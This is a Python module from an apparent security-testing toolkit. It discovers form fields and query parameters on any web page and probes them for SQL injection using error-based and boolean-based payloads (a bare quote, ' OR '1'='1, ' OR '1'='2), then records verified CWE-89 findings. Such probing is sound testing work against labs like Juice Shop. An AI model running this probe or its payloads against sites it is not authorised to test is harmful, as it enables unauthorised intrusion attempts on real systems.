"""Generic SQL injection probe (2026-12-25, follow-up to Y-09's `sqli_blind` wiring).

`sqli_blind.py` only ever tests Juice Shop's own login field. This module tries the same two
proven, documented techniques -- error-based and boolean-based (`BooleanDiffOracle`,
`red/verify/oracles/boolean_diff.py`) -- against a field it discovers on whatever page it is
pointed at, instead of one hard-coded field. Nothing about verification is new: it reuses the
same oracle classes and the same honest discipline (a candidate is kept only if `export_gate.
keep()` says the oracle actually verified it).

**What "discover" means here, precisely (no guessing beyond this):**
- Parse the page's HTML for `<form>` elements with the stdlib `html.parser` (no new
  dependency). A field is a *candidate* only if its `<input>`/`<textarea>` type is a plain
  text-like one (`text`, `search`, `number`, `email`, `tel`, `url`, or no `type` at all) --
  never `hidden`, `password`, `submit`, `button`, `checkbox`, `radio`, `file` or `reset`. A
  field whose name contains "csrf", "token" or "authenticity" (case-insensitively) is also
  excluded from candidates, so the request this module sends still carries that field's own
  original value unmodified and stays well-formed.
- If the page's own URL already has a query string (an API route like Juice Shop's
  `/rest/products/search?q=...`, not an HTML form at all), every one of its parameters except
  one literally named "submit" is a candidate too.
- At most `MAX_CANDIDATES` fields are tried, one at a time, in the order found.

**Honest limitations, stated plainly, not patched around:**
- No login flow of any kind. If a target's real page needs an authenticated session, pass an
  `http` whose cookie jar is already authenticated -- the same way every other engine in this
  package expects its own caller to have logged in first, not do that itself.
- No destructive payloads: every one is a read-only boolean condition (`' OR '1'='1`,
  `' OR '1'='2`) or a single unterminated quote, never `DROP`/`DELETE`/`UPDATE`/`UNION ...
  INTO`.
- Time-based blind SQLi (a sleep payload with no observable boolean or error difference) is
  **not** attempted. `TimingOracle`'s own module docstring says timing is only ever trusted to
  corroborate a verdict the boolean oracle already reached, never to carry one alone -- with no
  field-specific boolean baseline to corroborate here (unlike `sqli_blind.judge_login`, which
  already has one), there is nothing honest for a standalone timing check to add. A target only
  vulnerable to time-based blind SQLi, with no boolean or error signal at all, is a real gap
  this probe does not close.
- The boolean payloads (`' OR '1'='1` / `' OR '1'='2`) assume the one query structure they are
  written for: a quoted string the condition can be appended inside. A target whose query
  wraps the field differently (parentheses, a comment-based close, a numeric context) may
  still break with the error-based payload -- appending a single quote is far more forgiving --
  but not show a boolean difference with these two specific payloads. Confirmed live: Juice
  Shop's own product-search SQLi (`docs/evidence/red/2026-12-25_generic-sqli-lab-run.md`)
  verifies through the error-based path for exactly this reason; its boolean pair alone does
  not distinguish true from false there, because its real query needs a different closing
  shape than these two payloads supply.
- The default boolean signal (`BooleanDiffOracle.default_signal`: status + body length bucketed
  to 50 bytes) can still be fooled by a page whose content changes for a reason that has
  nothing to do with the injected value (a counter, a timestamp, an unrelated A/B flag). This
  is the project's own existing, documented generic signal (not invented here) -- it is a
  real residual false-positive risk inherent to testing an *unknown* target generically, which
  every engine in this package other than this one avoids by being hand-fitted to one known
  target instead.
"""

from dataclasses import dataclass
from html.parser import HTMLParser
from urllib.parse import parse_qs, urljoin, urlparse

from red.adapters.http import HttpResult, HttpTool
from red.verify.export_gate import keep
from red.verify.oracle import Candidate, VerifiedFinding
from red.verify.oracles.boolean_diff import BooleanDiffOracle

TRUE_PAYLOAD = "' OR '1'='1"
FALSE_PAYLOAD = "' OR '1'='2"
ERROR_PAYLOAD = "'"
VALID_LOOKING = "zzz-sqli-probe-1"  # a value with no SQL meaning, for the error-based control

MAX_CANDIDATES = 20

# Same list `sqli_blind._DB_ERROR_MARKERS` uses; duplicated rather than reached into that
# module's private name, so the two engines stay independent of each other's internals.
_DB_ERROR_MARKERS = (
    "sqlite_error", "sqlitedatabaseerror", "sequelizedatabaseerror", "syntax error",
    "ora-00933", "you have an error in your sql syntax", "unterminated quoted string",
)

_SKIP_TYPES = frozenset({"hidden", "password", "submit", "button", "checkbox", "radio", "file", "reset", "image"})
_SKIP_NAME_MARKERS = ("csrf", "token", "authenticity")


def _has_db_error(result: HttpResult) -> object:
    text = result.text.lower()
    return any(marker in text for marker in _DB_ERROR_MARKERS)


@dataclass(frozen=True)
class FormSpec:
    """One request shape to test: a method, a URL, every field's current value (sent
    unmodified except the one candidate under test), and which field names are candidates."""
    method: str
    action: str
    fields: dict[str, str]
    candidates: tuple[str, ...]


class _FormParser(HTMLParser):
    def __init__(self) -> None:
        super().__init__()
        self.forms: list[dict] = []
        self._current: dict | None = None

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        values = {k: (v or "") for k, v in attrs}
        if tag == "form":
            self._current = {"method": (values.get("method") or "GET").upper(), "action": values.get("action", ""),
                              "fields": {}, "candidates": []}
            self.forms.append(self._current)
        elif tag in ("input", "textarea") and self._current is not None:
            name = values.get("name")
            if not name:
                return
            field_type = values.get("type", "text").lower() if tag == "input" else "text"
            self._current["fields"][name] = values.get("value", "")
            if field_type not in _SKIP_TYPES and not any(m in name.lower() for m in _SKIP_NAME_MARKERS):
                self._current["candidates"].append(name)

    def handle_endtag(self, tag: str) -> None:
        if tag == "form":
            self._current = None


def discover_forms(html_text: str, page_url: str) -> list[FormSpec]:
    """Every `<form>` on the page, each with its candidate text-like fields."""
    parser = _FormParser()
    parser.feed(html_text)
    return [
        FormSpec(method=raw["method"], action=urljoin(page_url, raw["action"]) if raw["action"] else page_url,
                 fields=dict(raw["fields"]), candidates=tuple(raw["candidates"]))
        for raw in parser.forms
    ]


def discover_query_params(page_url: str) -> FormSpec | None:
    """The page URL's own query string, if it has one (an API route, not an HTML form) --
    every parameter except one literally named "submit" is a candidate."""
    parsed = urlparse(page_url)
    if not parsed.query:
        return None
    fields = {name: values[0] for name, values in parse_qs(parsed.query, keep_blank_values=True).items()}
    candidates = tuple(name for name in fields if name.lower() != "submit")
    if not candidates:
        return None
    base = page_url.split("?", 1)[0]
    return FormSpec(method="GET", action=base, fields=fields, candidates=candidates)


def _send(http: HttpTool, spec: FormSpec, field: str, payload: str) -> HttpResult:
    """Appends `payload` to the field's own current value, rather than replacing it outright.
    A field's existing value is sometimes the only clue to the query it ends up inside (Juice
    Shop's real search SQLi needs `apple'`, not a bare `'`, to reach the same broken string
    concatenation a user's own search term would) -- appending preserves that shape; replacing
    it loses it. One clear rule, applied the same way to every payload below."""
    values = dict(spec.fields)
    values[field] = values.get(field, "") + payload
    if spec.method == "GET":
        return http.request("GET", spec.action, params=values)
    return http.request("POST", spec.action, data=values)


def _candidate(url: str, field: str, *, title_suffix: str = "") -> Candidate:
    return Candidate(
        domain="web_session", title=f"Generic SQL injection in field '{field}'{title_suffix}",
        cwe_id="CWE-89", stride_category="Tampering", mitre_technique_id="T1190",
        target=url, severity="critical",
    )


def _probe_field(http: HttpTool, spec: FormSpec, field: str) -> VerifiedFinding | None:
    """Error-based first (lower false-positive risk: real apps essentially never emit a raw
    DB error string in normal operation), then boolean-based. The first that verifies wins."""
    error_result = _send(http, spec, field, ERROR_PAYLOAD)
    valid_result = _send(http, spec, field, VALID_LOOKING)
    verdict, proof = BooleanDiffOracle(
        error_result, valid_result, signal=_has_db_error,
        requests=[{"method": spec.method, "path": spec.action, "note": f"{field}={ERROR_PAYLOAD!r}"},
                  {"method": spec.method, "path": spec.action, "note": f"{field}=valid-looking"}],
    ).judge()
    finding = keep(_candidate(spec.action, field, title_suffix=" (error-based)"), verdict, proof)
    if finding is not None:
        return finding

    true_result = _send(http, spec, field, TRUE_PAYLOAD)
    false_result = _send(http, spec, field, FALSE_PAYLOAD)
    verdict, proof = BooleanDiffOracle(
        true_result, false_result,
        requests=[{"method": spec.method, "path": spec.action, "note": f"{field}={TRUE_PAYLOAD!r}"},
                  {"method": spec.method, "path": spec.action, "note": f"{field}={FALSE_PAYLOAD!r}"}],
    ).judge()
    return keep(_candidate(spec.action, field), verdict, proof)


def run(
    http: HttpTool, *, base_url: str, path: str = "/", max_candidates: int = MAX_CANDIDATES,
) -> VerifiedFinding | None:
    """Fetch `base_url + path`, discover candidate fields on it, and try each in turn.
    Returns the first verified finding, or `None` if nothing on this page verified -- including
    when discovery finds nothing to test at all."""
    url = base_url.rstrip("/") + path
    page = http.request("GET", url)
    specs = discover_forms(page.text, page.url)
    query_spec = discover_query_params(page.url)
    if query_spec is not None:
        specs.append(query_spec)

    tried = 0
    for spec in specs:
        for field in spec.candidates:
            if tried >= max_candidates:
                return None
            tried += 1
            finding = _probe_field(http, spec, field)
            if finding is not None:
                return finding
    return None
